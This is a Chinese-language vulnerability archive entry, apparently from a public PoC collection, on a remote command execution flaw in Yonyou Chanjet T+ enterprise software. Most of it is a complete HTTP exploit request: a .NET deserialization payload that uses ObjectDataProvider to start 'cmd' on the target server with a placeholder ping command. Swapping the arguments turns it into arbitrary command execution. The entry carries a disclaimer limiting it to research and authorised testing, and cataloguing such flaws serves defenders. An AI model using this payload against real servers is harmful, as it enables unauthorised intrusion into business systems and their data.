---
title: 用友畅捷通 T+ GetStoreWarehouseByStore 方法远程命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: 用友
product: 用友畅捷通T+
published: '2023-08-11'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/sh88SIZXv40S7_xwOkQdfSCFuW61nwOFFbAXOmATbraHrO-jFVDBjx8uKhM-DpypcnY-b1sSiLrxgQHFzq2Aa5TailLWAGLU0YZM7BpGrMDlkEUoZEGlZ4vVl8yJaQCkgFpp
references:
- https://gobysec.net/updates#Yonyou
---

# 用友畅捷通 T+ GetStoreWarehouseByStore 方法远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sh88SIZXv40S7_xwOkQdfSCFuW61nwOFFbAXOmATbraHrO-jFVDBjx8uKhM-DpypcnY-b1sSiLrxgQHFzq2Aa5TailLWAGLU0YZM7BpGrMDlkEUoZEGlZ4vVl8yJaQCkgFpp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：用友畅捷通T+
- **收录日期**：2023-08-11
- **PoC 状态**：Public

## 描述

用友畅捷通T+ 是一款智慧、灵动、时尚的基于互联网时代的企业管理软件。畅捷通T+存在远程命令执行漏洞，攻击者可利用该漏洞在目标服务器上执行任意命令。

## PoC

```http
POST /tplus/ajaxpro/Ufida.T.CodeBehind._PriorityLevel,App_Code.ashx?method=GetStoreWarehouseByStore HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
X-Ajaxpro-Method: GetStoreWarehouseByStore
Content-Type: text/plain
Content-Length: 553

{
 "storeID":{
  "__type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
  "MethodName":"Start",
  "ObjectInstance":{
   "__type":"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
   "StartInfo":{
    "__type":"System.Diagnostics.ProcessStartInfo, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "FileName":"cmd",
    "Arguments":"/c ping -n 3 x"
   }
  }
 }
}
```

独立文件：[`pocs/2023/2023_用友畅捷通-t-getstorewarehousebystore-方法远程命令执行漏洞.http`](../../pocs/2023/2023_用友畅捷通-t-getstorewarehousebystore-方法远程命令执行漏洞.http)


## 参考链接

- https://gobysec.net/updates#Yonyou
